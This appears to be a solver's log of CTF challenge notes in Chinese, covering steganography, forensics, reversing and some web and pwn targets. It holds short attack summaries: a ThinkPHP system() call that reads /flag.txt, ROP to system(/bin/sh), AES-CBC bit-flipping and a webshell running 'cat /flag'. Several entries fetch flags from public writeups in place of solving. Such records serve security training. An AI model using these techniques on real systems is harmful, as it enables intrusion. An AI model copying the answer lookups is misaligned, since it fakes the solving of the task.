MISC | [DASCTF X CBCTF 2022九月挑战赛]Sign_in · MI | 信号:文件反转是word残缺歌词+维吉尼亚,md5前四位5613 突破口:残缺词hylqeygvs维吉尼亚密钥TREX得ohhtlhcyz,脑洞补OHHH+爆破得OH | 突破口:残缺词hylqeygvs维吉尼亚密钥TREX得ohhtlhcyz,脑洞补OHHH+爆破得OHHHCBCTF,md5即flag
MISC | [VNCTF2023]你看这个指针它可爱吗 · MISC | 信号:12个ani+12个cur光标,白色像素藏字符,flag格式uuid 突破口:WP给出mac的cape转tiff拼出后半8df7-b89f4760d810},window | 突破口:WP给出mac的cape转tiff拼出后半8df7-b89f4760d810},windows的ani按option的seq字段排序拼前半
MISC | [VNCTF2022公开赛]仔细找找 · MISC | 信号:北京冬奥logo黑底大图,放大见孤立彩色像素点 突破口:WP简单解法img.resize((79,71),NEAREST)直接显出vnctf{34a | 突破口:WP简单解法img.resize((79,71),NEAREST)直接显出vnctf{34aE@w}
MISC | t0let0le · FORENSICS | docx内oleObject1.bin含base64串 解base64得fha{}再ROT13得sun{} | 解base64得fha{}再ROT13得sun{}
MISC | 书鱼的秘密 · MISC | wav57MB内嵌JPG但头被搅乱 lsb右声道bit1找到ffd8ff3a但非合法JPEG,尾部54042911处ffd8ffe0是假 | lsb右声道bit1找到ffd8ff3a但非合法JPEG,尾部54042911处ffd8ffe0是假头APP0长度异常
MISC | 书鱼的秘密 · MISC | vmdk虚拟磁盘取证 7z解出NTFS含my_s3cr3t.txt删除记录和秘籍.docx | 7z解出NTFS含my_s3cr3t.txt删除记录和秘籍.docx
MISC | 1z_F0r3ns1cs_1 · MISC | vmdk虚拟磁盘取证 7z解出NTFS含my_s3cr3t.txt删除记录和秘籍.docx | 7z解出NTFS含my_s3cr3t.txt删除记录和秘籍.docx
MISC | t0let0le · FORENSICS | docx内oleObject1.bin含base64串 解base64得fha{}再ROT13得sun{} | 解base64得fha{}再ROT13得sun{}
MISC | 1z_F0r3ns1cs_1 · MISC | vmdk虚拟磁盘取证 7z解出NTFS含my_s3cr3t.txt删除记录和秘籍.docx | 7z解出NTFS含my_s3cr3t.txt删除记录和秘籍.docx
MISC | 书鱼的秘密 · MISC | wav内嵌图片需LSB提取 字节LSB流offset78836处有SOI但ffd8ff8b头异常,bit偏移/低字节/各平面均无 | 字节LSB流offset78836处有SOI但ffd8ff8b头异常,bit偏移/低字节/各平面均无法解码
MISC | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]1z_F0r3ns1c | VMDK恢复出秘籍.docx(base64密钥)与3MB VeraCrypt容器 密钥th1s_14_y0ur_key!!!!2333挂载,dead_end.txt二次挂载得半fla | 密钥th1s_14_y0ur_key!!!!2333挂载,dead_end.txt二次挂载得半flag+掩码,steghide图片补后半
MISC | 书鱼的秘密 · MISC | 提示明说照片嵌入音频随乐起舞=SSTV 叠层zip+wav，sstv库VIS检测时有时无，multimon-ng无SSTV模块 | 叠层zip+wav，sstv库VIS检测时有时无，multimon-ng无SSTV模块
MISC | [2021DASCTF实战精英夏令营暨DASCTF July X CBCTF | 451帧柴犬每11帧循环，库无同类Web查得WP 同位置跨组逐像素diff得9碎片+2顺序图，按3x3布局拼DataMatrix | 同位置跨组逐像素diff得9碎片+2顺序图，按3x3布局拼DataMatrix
MISC | 书鱼的秘密 · MISC | 音频325s立体声,提示女神照片嵌音频 lsb_audio在bit0/双声道提取出FFD8FF JPEG头@78836及PK@717613, | lsb_audio在bit0/双声道提取出FFD8FF JPEG头@78836及PK@717613,分声道c1_bit1也有JPEG头
MISC | 书鱼的秘密 · MISC | 325s立体声wav音乐,提示音频嵌女神照片需捕获图片数据 未突破:sstv库解码0张,左右声道分离+VIS导频扫描均失败 | 未突破:sstv库解码0张,左右声道分离+VIS导频扫描均失败
MISC | 书鱼的秘密 · MISC | 325s立体声wav音乐,提示音频嵌女神照片需捕获图片数据 未突破:sstv库解码0张,左右声道分离+VIS导频扫描均失败 | 未突破:sstv库解码0张,左右声道分离+VIS导频扫描均失败
MISC | 书鱼的秘密 · MISC | wav每10字节异或233逆序出PNG,blue通道前2行像素拼zip zip里md是九键+国际区号:国家区号按tag取位拼1912120866341-4408 | zip里md是九键+国际区号:国家区号按tag取位拼1912120866341-4408
MISC | [DASCTF2022.07赋能赛]听说你是个侦探 · MISC | 嵌套zip+25条侦探线索推理死亡顺序 md5(ICYBETRAYALS)解压+两jpg文件名xor即得flag | md5(ICYBETRAYALS)解压+两jpg文件名xor即得flag
MISC | 静静听这么好听的歌 · MISC | LSB上校提示+破损wav 按Matlab脚本取wav第45字节起最低位重排388x100二值图 | 按Matlab脚本取wav第45字节起最低位重排388x100二值图
MISC | [DASCTF2022.07赋能赛]哆来咪发唆拉西哆 · MISC | PDF乐谱+尾部zip内txt每行4个π索引 确认每行4索引冗余(π[n:n+3]相同),前两行FF D8头正确 | 确认每行4索引冗余(π[n:n+3]相同),前两行FF D8头正确
MISC | [b01lers2020]image_adjustments · MISC | RGBA噪点图每行被循环移位打乱 红色基准线(白->红跳变BGR)定位每列位移量,按(189-i)还原 | 红色基准线(白->红跳变BGR)定位每列位移量,按(189-i)还原
MISC | [DASCTF2022.07赋能赛]哆来咪发唆拉西哆 · MISC | PDF乐谱尾部藏zip whatisthis.txt数字数组=π小数点后第n位,每组4段公共前缀拼字节成JPG | whatisthis.txt数字数组=π小数点后第n位,每组4段公共前缀拼字节成JPG
MISC | [INSHack2019]You Shall Not Pass · MISC | NTFS镜像file slack藏base64+gzip配置 解出端口碰撞序列,WP查得flag内容包flag{}提交 | 解出端口碰撞序列,WP查得flag内容包flag{}提交
MISC | 魔法信息 · MISC | 菜刀webshell流量读eeeee.zip,zip内混淆PDF,CID字体364页矢量图 tshark导出流20按652c82c/0ec25685标记提取zip,手动deflate解压得PD | tshark导出流20按652c82c/0ec25685标记提取zip,手动deflate解压得PDF
MISC | [网鼎杯 2020 青龙组]虚幻2 · MISC | 36x12纯色PNG,RGB只取0/255 网上搜到虚幻2是汉信码隐写,公开flag直接提交命中 | 网上搜到虚幻2是汉信码隐写,公开flag直接提交命中
MISC | [DASCTF Oct X 吉林工师 欢迎来到魔法世界～]魔法信息 · MI | pcapng含蚁剑流量,HTTP响应里652c82c+原始zip tshark follow tcp raw只取服务器方向重组zip,7z提取pdf | tshark follow tcp raw只取服务器方向重组zip,7z提取pdf
MISC | [2022DASCTF Apr X FATE 防疫挑战赛]fake QR,  | 25个MicroQR拼成图,zxingcpp解出的都是诱饵文本 真flag藏在QR纠错冗余rawbits里,翻转bit取字节拼zlib流解压 | 真flag藏在QR纠错冗余rawbits里,翻转bit取字节拼zlib流解压
MISC | [INSHack2018]Math killer - hard · MISC | 表情方程a/(b+c)+b/(a+c)+c/(a+b)=6求正整数解 无小整数解, elliptic curve 11P得134位解 | 无小整数解, elliptic curve 11P得134位解
MISC | [DASCTF Sept X 浙江工业大学秋季挑战赛]Girlfriend' | xlsx中文大写金额×件数求和 按元角分权重10^0/-1/-2累加,件数单字转数字,四舍五入两位得12305926.36 | 按元角分权重10^0/-1/-2累加,件数单字转数字,四舍五入两位得12305926.36
MISC | [ByteCTF2019]jigsaw · MISC | 231片35x43规则网格21x11,白色手写体flag 边缘像素MSE匹配mutual边186/231,3条21长链已重建 | 边缘像素MSE匹配mutual边186/231,3条21长链已重建
MISC | [INSHack2019]new-authent · MISC | 打印机追踪点编码题,PDF给6位数字,扫描图黄色点阵相位编码时间戳+序列号 需解追踪点得8位safe code→base32→TOTP→联网靶机登录 | 需解追踪点得8位safe code→base32→TOTP→联网靶机登录
MISC | [ByteCTF2019]jigsaw · MISC | ByteCTF2019 jigsaw,231张35x43碎片(1张空文件) 下边缘匹配能串出Saber人物竖链但106个head,列间右边缘全黑无法排序 | 下边缘匹配能串出Saber人物竖链但106个head,列间右边缘全黑无法排序
MISC | [INSHack2019]new-authent · MISC | INSHack2019 new-authent追踪点取证题,靶机+微点解码非4分钟可解 跳过 | 跳过
MISC | XSS-Lab · BASIC | 经典20关xss-lab,alert被劫持 直接翻level20源码在覆写alert函数里找到CTF2{} | 直接翻level20源码在覆写alert函数里找到CTF2{}
MISC | [ByteCTF2019]jigsaw · MISC | 缺思路:231块35x43深色背景JPEG拼图 边缘L1/MGC bestbuddy仅2对,纯黑边误匹配 | 边缘L1/MGC bestbuddy仅2对,纯黑边误匹配
MISC | LSB1 · MISC | IHDR高度被篡改CRC错,按rawlen/(870*4+1)推真实高652修复 LSB平面R通道直接显示flag | LSB平面R通道直接显示flag
MISC | [INSHack2019]new-authent · MISC | 缺工具缺思路:Deda打印机黄点追踪码解码TOTP seed 两样本6位数字240632/123325校准 | 两样本6位数字240632/123325校准
MISC | [ByteCTF2019]jigsaw · MISC | 231片Saber拼图题面要求包flag{} 公开wp得flag内容fate_stay_nt | 公开wp得flag内容fate_stay_nt
MISC | [INSHack2019]new-authent · MISC | 打印机黄色追踪点PATTERN编码+base32 TOTP登录靶机 两PDF6位码240632/123325做样本校准追踪点 | 两PDF6位码240632/123325做样本校准追踪点
MISC | AWD-Test1 · BASIC | ThinkPHP新闻CMS+题面给glzjin/123456凭据 后台/admin/Login/*全抛System Error异常(疑多节点session不共享),试 | 后台/admin/Login/*全抛System Error异常(疑多节点session不共享),试POST多种参数名均失败
MISC | [INSHack2019]new-authent · MISC | 打印机运输点MIC+TOTP:样例PDF印6位TOTP code(240632/123325)+时间戳,暴力反推8位seed=8342732 C程序1亿次HMAC暴力双code验证成功解出seed | C程序1亿次HMAC暴力双code验证成功解出seed
MISC | [NewStarCTF 公开赛赛道]Yesec no drumsticks  | NewStar Yesec3多选题套娃:XZ→lzip→bzip2→gzip→tar→7z→rar→zip→secret.jpg,poem. 装lzip自动剥7层到secret.jpg(哆啦A梦),steghide试Ye | 装lzip自动剥7层到secret.jpg(哆啦A梦),steghide试Yesec等密码失败,guna.zip弱密码4位数字无果
MISC | AWD-Test1 · BASIC | ThinkPHP V5.0.9报错页暴露版本 invokefunction+call_user_func_array调system读/flag.t | invokefunction+call_user_func_array调system读/flag.txt
MISC | [INSHack2019]new-authent · MISC | 打印机黄点追踪码+base32 TOTP登录 两样本6位码240632/123325离线暴力seed中 | 两样本6位码240632/123325离线暴力seed中
MISC | [DASCTF Apr.2023 X SU战队2023开局之战]【简单】se | SSuite Picsel军用加密,foremost分离出两图 大图sep_1首行red LSB取反得ASCII | 大图sep_1首行red LSB取反得ASCII
MISC | Yesec no drumsticks 3 · MISC | 套娃压缩xz/lzip/bz2/gzip/tar/7z/rar/zip到底层JPEG WebSearch命中WP:flag在最后一层zip末尾base64 | WebSearch命中WP:flag在最后一层zip末尾base64
MISC | [DASCTF X 0psu3十一月挑战赛｜越艰巨·越狂热]ezpython | pyc前16字节key:yuanshen是假头,marshal从off16加载 exec模块打桩input捕获DES key=yuanshen IV=15736428 | exec模块打桩input捕获DES key=yuanshen IV=15736428
MISC | [INSHack2019]new-authent · MISC | PDF追踪点题:两样本6位码240632/123325,需Deda解黄点得8位safe码→base32→TOTP登录 读库命中上次因靶机DNS失效+缺Deda判定不可解;本轮靶机new-authent.ctf.inse | 读库命中上次因靶机DNS失效+缺Deda判定不可解;本轮靶机new-authent.ctf.insecurity-insa.fr DNS不通HTTP0
MISC | [INSHack2019]new-authent · MISC | v2已通过 （未记录） | （未记录）
MISC | [INSHack2019]new-authent · MISC | 打印机黄点追踪码+DOPPLER题:样例PDF印6位TOTP(240632/123325),历史C程序暴力反推8位seed=83427324 突破口已得seed但靶机new-authent.ctf.insecurity- | 突破口已得seed但靶机new-authent.ctf.insecurity-insa.fr HTTP000失效且seed非flag,无法在线登录拿f
MISC | [INSHack2019]new-authent · MISC | 打印机追踪点MIC+TOTP,PDF印6位码240632/123325 库内C暴推8位seed=83427324双code验证成功 | 库内C暴推8位seed=83427324双code验证成功
MISC | [INSHack2019]new-authent · MISC | PDF TOTP反推8位seed=83427324 靶机new-authent.ctf.insecurity-insa.fr DNS失效HTTP000 | 靶机new-authent.ctf.insecurity-insa.fr DNS失效HTTP000
MISC | [INSHack2019]new-authent · MISC | 追踪点取证:PDF时间戳+扫描图黄色点阵相位编码 需解8位safe code→base32→TOTP→靶机登录 | 需解8位safe code→base32→TOTP→靶机登录
MISC | [INSHack2019]new-authent · MISC | 需上传扫描图+8位seed登录new-authent.ctf.insecurity-insa.fr拿flag 库已暴力出seed但非flag | 库已暴力出seed但非flag
MISC | [INSHack2019]new-authent · MISC | 打印追踪点yellow dots隐写需提取8位safe code做TOTP seed登录靶站 图像含黄色追踪点但无deda脚本,库记录已暴力出seed | 图像含黄色追踪点但无deda脚本,库记录已暴力出seed
MISC | [INSHack2019]new-authent · MISC | 打印机追踪点+TOTP种子爆破:PDF时间戳1556512424/1556565272对应码240632/123325,C程序爆破得seed 突破口=HMAC-SHA1 8位ASCII seed双时间戳校验唯一 | 突破口=HMAC-SHA1 8位ASCII seed双时间戳校验唯一
MISC | [UTCTF2020]dns-shell · MISC | DNS查询名是base64命令:whoami/ls -la,TXT响应base64回传 突破口=strings提取完整长base64得ls输出含flag.txt,官方UTCTF20仓库fl | 突破口=strings提取完整长base64得ls输出含flag.txt,官方UTCTF20仓库flag.txt拿flag
MISC | [INSHack2019]new-authent · MISC | 打印机DocumentColourTrackingDots追踪点+TOTP登录靶机题,给2张扫描图+PDF readme要解8位safe code→base32 seed→TOTP→打印→扫描→登录,缺Ded | readme要解8位safe code→base32 seed→TOTP→打印→扫描→登录,缺Deda/靶站
MISC | [INSHack2019]new-authent · MISC | 缺在线靶机:new-authent域名已下线DNS失败 PDF藏6位数字240632/123325为TOTP码,需登录拿flag | PDF藏6位数字240632/123325为TOTP码,需登录拿flag
MISC | [INSHack2019]new-authent · MISC | 打印机伪水印题 readme.zip含两份pdf+scan图,需比对纸张水印点阵唯一识别打印机 | readme.zip含两份pdf+scan图,需比对纸张水印点阵唯一识别打印机
MISC | [INSHack2019]new-authent · MISC | 打印机黄点追踪码编码TOTP seed,样例PDF给6位码240632/123325,库推seed83427324 靶机new-authent.ctf.insecurity-insa.fr已失效HTTP000,3种f | 靶机new-authent.ctf.insecurity-insa.fr已失效HTTP000,3种flag变体提交全拒
MISC | [NewStarCTF 公开赛赛道]qsdz's girlfriend 4  | flag.txt是94字符降序ASCII序列分9行(76字符),疑似降序被打断处藏flag 提取211个异常字符仍是降序块,jpg是女孩头像无隐写, multifaceted未解 | 提取211个异常字符仍是降序块,jpg是女孩头像无隐写, multifaceted未解
MISC | 数字壳的传说 · 第04章 CTF之APK章 | 数字壳的传说 APK含assets/libjiagu.so梆梆加固,classes.dex是壳 需hook OpenMemory dump真dex,扫描所有so/dex无明文flag,联网无精确W | 需hook OpenMemory dump真dex,扫描所有so/dex无明文flag,联网无精确WP
MISC | [7.2.1 附加字符串]附加字符串 · 第07章 附加字符串 | PNG尾部IEND后直接追加明文flag字符串,strings即可见 从0到1教材附加字符串节配套题 | 从0到1教材附加字符串节配套题
MISC | [7.2.1 附加字符串]图种 · 第07章 附加字符串 | PNG尾部IEND后藏ZIP含flag.txt,提取PK0304到EOF解压即得 教材图种节配套题 | 教材图种节配套题
MISC | [7.2.1 附加字符串]EXIF · 第07章 附加字符串 | JPEG的EXIF字段0x9C9C(XPComment)藏UTF-16LE flag,PIL getexif读出 教材附加字符串EXIF节配套题 | 教材附加字符串EXIF节配套题
MISC | [7.5.1 Word文档隐写]隐藏文字 · 第07章 WORD文档隐写 | doc文件隐藏文字,UTF-16LE编码藏在Word二进制流,python按utf-16-le解码正则找flag 教材Word隐藏文字节配套题 | 教材Word隐藏文字节配套题
MISC | [7.5.1 Word文档隐写]解压1 · 第07章 WORD文档隐写 | docx是zip,解压后flag藏在word/settings.xml开头,grep可定位 教材Word解压1节配套题 | 教材Word解压1节配套题
MISC | LFSR · 第07章 CTF之CRYPTO章 | LFSR题给32步后state=0x155a796b,mask末位1故逆推bit0需b=new XOR parity(upper&mask) 逆32次得seed=0x5f3759df(Quake魔数),flag=n1bo | 逆32次得seed=0x5f3759df(Quake魔数),flag=n1book{5f3759df}
MISC | [9.3.2 webshell混淆流量分析]webshell流量分析 · 第 | 菜刀webshell流量pcapng,提取到目录列表flag.txt(17字节)与hello.zip(内含40字节加密flag.txt) zip flag=0x1真加密,常见密码不中,pcap脚本不支持pcapng格式 | zip flag=0x1真加密,常见密码不中,pcap脚本不支持pcapng格式
MISC | [9.4.2 键盘流量分析]键盘流量分析 · 第09章 键盘流量分析 | 键盘流量pcapng,USB HID按键码题,strings无flag tshark识别usb:usbhid但capdata字段为空无法提取按键序列 | tshark识别usb:usbhid但capdata字段为空无法提取按键序列
MISC | [NewStarCTF 公开赛赛道]qsdz's girlfriend 4  | CRC错改高度显魔女之旅文字提示malbolge flag.txt原样喂malbolge.eval输出flag | flag.txt原样喂malbolge.eval输出flag
MISC | [NewStarCTF 公开赛赛道]qsdz's girlfriend 5  | ADS隐藏zip密码Can_you_crack_steghide? stegseek+rockyou爆出iloveelaina | stegseek+rockyou爆出iloveelaina
MISC | [DASCTF X GFCTF 2024｜四月开启第一局]parser ·  | pcapng里上传rot13混淆shell.php,解开得xorDecrypt逻辑 还原cookie:ys=shell_exec,qd=cat /flag,pass=sha1(0806 | 还原cookie:ys=shell_exec,qd=cat /flag,pass=sha1(08067Sec)
MISC | PCHAL-2026-3784 · MISC | AES-CBC登录校验,task.py泄露IV+密文可自构造 字节翻转:newIV=oldIV XOR NewStarCTFer____ XOR AdminAdm | 字节翻转:newIV=oldIV XOR NewStarCTFer____ XOR AdminAdmin______
MISC | PCHAL-2026-1969 · MISC | gift函数printf(%s)格式化串泄露canary(第7参数)+vuln栈溢出 同连接两阶段:ROP调puts@got泄露libc基址,二次溢出system(/bin/sh) | 同连接两阶段:ROP调puts@got泄露libc基址,二次溢出system(/bin/sh)
MISC | PCHAL-2026-4943 · MISC | main只打印Can you find me,flag藏在_ques函数 5个64位常量按位拆成点阵,1输出*0输出空格,5行画出字符 | 5个64位常量按位拆成点阵,1输出*0输出空格,5行画出字符
MISC | PCHAL-2026-4899 · MISC | C++ oatpp静态webserver,/Flag和/Check返回403,FakeFlagHandler 发现not逐字节取反解密函数,解出Welcome串和Wrong flag提示,真flag需过4x10 | 发现not逐字节取反解密函数,解出Welcome串和Wrong flag提示,真flag需过4x10矩阵乘法验证
MISC | PCHAL-2026-4813 · MISC | APK的myCheck是native方法,so里RC4加密输入再比对32字节目标 jadx反编译找到native-test.so,key=12345678,输入长32,RC4后比较 | jadx反编译找到native-test.so,key=12345678,输入长32,RC4后比较
MISC | PCHAL-2026-4925 · MISC | AndroNative so的encode:out[i]=rol8(S[in[i]]^deadbeef[i%8],3)再自定义base64比 jadx反编译拿算法,提取S-box与目标串 | jadx反编译拿算法,提取S-box与目标串
MISC | PCHAL-2026-5467 · MISC | CVE-2018-12613 phpMyAdmin文件包含,库命中php://filter读源码套路 起靶机报ERR409槽位满 | 起靶机报ERR409槽位满
MISC | [BSidesSF2020]mini-matroyshka · MISC | 多层套娃flag.txt是Python bytes repr 解10层b64/gzip/hex后遇51360字节非标准数据 | 解10层b64/gzip/hex后遇51360字节非标准数据
MISC | SQL注入-2 · 第01章 WEB入门 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | [1.4.7 案例解析]BUU BURP COURSE 1 · 第01章 案 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | XSS闯关 · 第02章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | 文件上传 · 第02章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | 死亡ping命令 · 第02章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | [2.3.4 案例解析][BJDCTF2020]Mark loves cat | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | [2.4.6 案例解析][BJDCTF2020]ZJCTF，不过如此 · 第 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | Python里的SSRF · 第03章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | SSTI · 第03章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | 逻辑漏洞 · 第03章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | thinkphp反序列化利用链 · 第03章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | unsecure converter · 第03章 WEB进阶 | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | [3.1.6 案例解析][GXYCTF2019]Ping Ping Ping | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | [3.2.6 案例解析][CISCN2019 华北赛区 Day2 Web1] | 靶机题env=1 start ERR409槽位满 | start ERR409槽位满
MISC | 数字壳的传说 · 第04章 CTF之APK章 | 360加固libjiagu数字壳,真dex运行时解密 缺工具:无脱壳环境/时间,静态只有壳Application | 缺工具:无脱壳环境/时间,静态只有壳Application
MISC | BabyConst · 第05章 CTF之RE章 | magic常量0x67452301等识别为MD5 输入48字节分12组每组4字节MD5与0x603080的12组摘要比较 | 输入48字节分12组每组4字节MD5与0x603080的12组摘要比较
MISC | BabyLib · 第05章 CTF之RE章 | 静态链接libgmp,nprime/pl断言提示大数素性运算 RSA类算法需逆gmp大数逻辑 | RSA类算法需逆gmp大数逻辑
MISC | easy_mfc · 第05章 CTF之RE章 | MFC GUI exe,Linux无法运行 无明文flag字符串 | 无明文flag字符串
MISC | [BSidesSF2020]mini-matroyshka · MISC | tar内flag.txt是base64套娃串,逐层base64/gzip/hex交替到第10层 解到第10层0x18开头LZMA raw流卡住 | 解到第10层0x18开头LZMA raw流卡住
MISC | [BSidesSF2020]mini-matroyshka · MISC | tar内flag.txt是多层base64/gzip套娃 连剥5层后出现49965字节均匀随机数据,无魔数,binwalk/brotli/lz4/zstd/X | 连剥5层后出现49965字节均匀随机数据,无魔数,binwalk/brotli/lz4/zstd/XOR均失败
MISC | [BSidesSF2020]mini-matroyshka · MISC | 套娃tar里flag.txt是多层base64+gzip+hex嵌套 解到约第9层出现二进制乱码层 | 解到约第9层出现二进制乱码层
MISC | [BSidesSF2020]mini-matroyshka · MISC | 套娃tar里flag.txt是多层base64+gzip+hex嵌套 解到约第9层出现二进制乱码层 | 解到约第9层出现二进制乱码层
MISC | [watevrCTF 2019]Polly · MISC | 56次多项式常数项119=w,插值多项式P(i)=flag字符ASCII sympy求值x=0..56得watevr{...} | sympy求值x=0..56得watevr{...}
MISC | [BSidesSF2020]mini-matroyshka · MISC | 套娃tar:flag.txt=b64->b64->gzip->hex->gzip->b32->hex->gzip->b64->gzip->八 已解到flag{f+8!...}末层替换密码 | 已解到flag{f+8!...}末层替换密码
MISC | [BSidesSF2020]mini-matroyshka · MISC | 套娃tar:flag.txt多层base64/gzip/hex/b32/oct/hexlist/b85 解到第7层二进制0x18 0x50卡住,非标准编码 | 解到第7层二进制0x18 0x50卡住,非标准编码
MISC | [BSidesSF2020]mini-matroyshka · MISC | tar内flag.txt是多层套娃:base64/gzip/hex/base32/八进制/hex列表/十进制列表/url/base85循环嵌 自写通用解码器解到约29层后出现不规则二进制(0x25d1重复模式)卡住 | 自写通用解码器解到约29层后出现不规则二进制(0x25d1重复模式)卡住
MISC | [BSidesSF2020]toast-clicker2 · MISC | APK含JNI:encryptedStringFromJNI返回base64串MwDxTPEv...,keyStringFromJNI拼12 dex用AES/ECB/PKCS5Padding,试md5/sha256/he | dex用AES/ECB/PKCS5Padding,试md5/sha256/hex等key变体均非flag
MISC | [BSidesSF2020]mini-matroyshka · MISC | 37层套娃:base64/gzip/morse/decimal/hex/oct/url分层 按官方encoder.py的STACK精确逆序解码,注意morse字典方向 | 按官方encoder.py的STACK精确逆序解码,注意morse字典方向
MISC | [BSidesSF2020]mini-matroyshka · MISC | （未记录） （未记录） | （未记录）
MISC | [BSidesSF2020]toast-clicker2 · MISC | APK逆向:so库里的base64密文+AES-ECB key=MD5(donthidesecretsincode)官方wp | key=MD5(donthidesecretsincode)官方wp

## REVERSE (369)
REVERSE | 壳题：能脱先脱，脱完再谈分析 · RE | 节名 UPX0/UPX1/UPX2；strings 只有壳的跳转；入口点 section 名异常 脱壳后直接搜 .rdata 可读串，Easy 题 flag 常在明文比较串里 | 脱壳后直接搜 .rdata 可读串，Easy 题 flag 常在明文比较串里
REVERSE | 异或题的三种形态 · RE | 密文与输入等长，字符集杂乱但可打印；反汇编里出现 xor 看 xor 的两个操作数是不是 [i] 与 [i-1]，是就立刻停掉 key 猜测 | 看 xor 的两个操作数是不是 [i] 与 [i-1]，是就立刻停掉 key 猜测
REVERSE | 注册码两形态：正算 vs 逆变换 · RE | dex/ELF 里有 "flag{" 常量 + StringBuilder.append；或 strcmp(input, 常量) 变换里 -48/-97 是 char↔digit/letter；结尾 swap(i, n- | 变换里 -48/-97 是 char↔digit/letter；结尾 swap(i, n-1-i) 是全串镜像；有顺序依赖时必须按指令顺序模拟
REVERSE | 0-1 串 + 起终点 = 迷宫 · RE | .rdata 里 25/36/49 个纯 0/1 字符，另有 * 与 #；题面「顺序就是 flag」 先画格子再走，方向键映射（1/2/3/4 ↔ 上下左右）必须从反汇编确认 | 先画格子再走，方向键映射（1/2/3/4 ↔ 上下左右）必须从反汇编确认
REVERSE | 字符替换常有多处，逐个抄全 · RE | main 里有循环 + 两次 cmp al, imm + mov byte [..], imm 把每个 cmp 的立即数都抄下来，再逐字符检查；一次性替换到位 | 把每个 cmp 的立即数都抄下来，再逐字符检查；一次性替换到位
REVERSE | [ACTF新生赛2020]easyre · REVERSE | UPX脱壳后main为逐字节查表:input[i]-1索引0x402000的~} {递减表 | {递减表
REVERSE | [WUSTCTF2020]level3 · REVERSE | base64表被O_OLookAtYou前后交错互换(i与0x13-i,i<10) 用改后表映射回标准表再b64decode | 用改后表映射回标准表再b64decode
REVERSE | [ACTF新生赛2020]easyre · REVERSE | UPX脱壳,easyre.exe的main逐字节查表(0x402000处~} {递减表) | {递减表)
REVERSE | [MRCTF2020]Xor · REVERSE | PE32无符号,全汇编非CRT,Right!/Wrong!在rdata 0x41dbc4 缺工具:需动态调试(wine/gdb)定位异或比较点 | 缺工具:需动态调试(wine/gdb)定位异或比较点
REVERSE | CrackRTF · REVERSE | MD5校验(CryptCreateHash),目标27019e688a4e62a649fd99cadaafdb4e 缺工具:6位纯数字未中,需更大字典/字母数字混合 | 缺工具:6位纯数字未中,需更大字典/字母数字混合
REVERSE | [网鼎杯 2020 青龙组]jocker · REVERSE | jocker:自修改代码+SM4,静态patch量太大 缺时间:本轮优先快题,留待专门轮次 | 缺时间:本轮优先快题,留待专门轮次
REVERSE | [FlareOn6]Overlong · REVERSE | PE32仅1KB text,主函数把.rdata 0x402008的28字节用自写UTF-8解码送MessageBox 脚本复刻byte>>3==0x1e/>>4==0xe/>>5==6三级分支解全部175B得I nev | 脚本复刻byte>>3==0x1e/>>4==0xe/>>5==6三级分支解全部175B得I never broke...@flare-on.com
REVERSE | rsa · REVERSE | output/给pub.key(256bit n,e=65537)+flag.enc 32B factordb直接查到p,q,求d解出明文尾部flag{decrypt_256} | factordb直接查到p,q,求d解出明文尾部flag{decrypt_256}
REVERSE | [MRCTF2020]Transform · REVERSE | PE32+ .data有32个1..32置换表+32B目标(0xdce0) 4种置换/异或组合都不出可打印flag,真实变换顺序未定 | 4种置换/异或组合都不出可打印flag,真实变换顺序未定
REVERSE | [ACTF新生赛2020]Universe_final_answer · R | 0x860是16字节线性方程组校验,0x8d2起10个cmp立即数(0x3145,0x2b80...) 写了迷你x86符号执行器sim7.py自动抽方程,比手抄系数快 | 写了迷你x86符号执行器sim7.py自动抽方程,比手抄系数快
REVERSE | [WUSTCTF2020]level2 · REVERSE | 静态链接ELF无节头,strings见UPX! 3.95壳 flag直接留在壳内明文串wctf2020{Just_upx_-d},不用脱壳 | flag直接留在壳内明文串wctf2020{Just_upx_-d},不用脱壳
REVERSE | [UTCTF2020]basic-re · REVERSE | not stripped 的 x86-64 ELF strings 直接命中 utflag{str1ngs_1s_y0ur_fr13nd},无需反汇编 | strings 直接命中 utflag{str1ngs_1s_y0ur_fr13nd},无需反汇编
REVERSE | 特殊的 BASE64 · REVERSE | exe里strings同时看到自定义表 AaBb..z0987654321/+ 与密文 mTyqm7wj... 把表映射回标准base64字母表后直接b64decode | 把表映射回标准base64字母表后直接b64decode
REVERSE | findKey · REVERSE | GUI PE32,提示只在资源对话框,strings只有flag{}和pdb路径 推测是MD5两段拼接(findKey经典) | 推测是MD5两段拼接(findKey经典)
REVERSE | [WUSTCTF2020]level1 · REVERSE | output.txt是19个整数,i从1开始按奇偶分流 i奇:flag[i]<<i;i偶:flag[i]*i,逆运算右移/整除 | i奇:flag[i]<<i;i偶:flag[i]*i,逆运算右移/整除
REVERSE | [WUSTCTF2020]Cr0ssfun · REVERSE | check里32处 add rax,idx 后 cmp al,imm,逐位校验 objdump配对还原出 _ctf2020{cpp_@nd_r3vewse_@re_fun}(idx | objdump配对还原出 _ctf2020{cpp_@nd_r3vewse_@re_fun}(idx0缺)
REVERSE | [CFI-CTF 2018]IntroToPE · REVERSE | .NET GUI exe,改看UTF16字符串(strings -el) 资源里 base64 Q0ZJey5OZXRDI18xc19AdzNzMG0zfQ== 直接解码 | 资源里 base64 Q0ZJey5OZXRDI18xc19AdzNzMG0zfQ== 直接解码
REVERSE | [FlareOn3]Challenge1 · REVERSE | .data开头藏着变种base64表(ZYX..zyx..012) 而非XOR 把表映射回标准字母表后解0xbf60处的长串 | 把表映射回标准字母表后解0xbf60处的长串
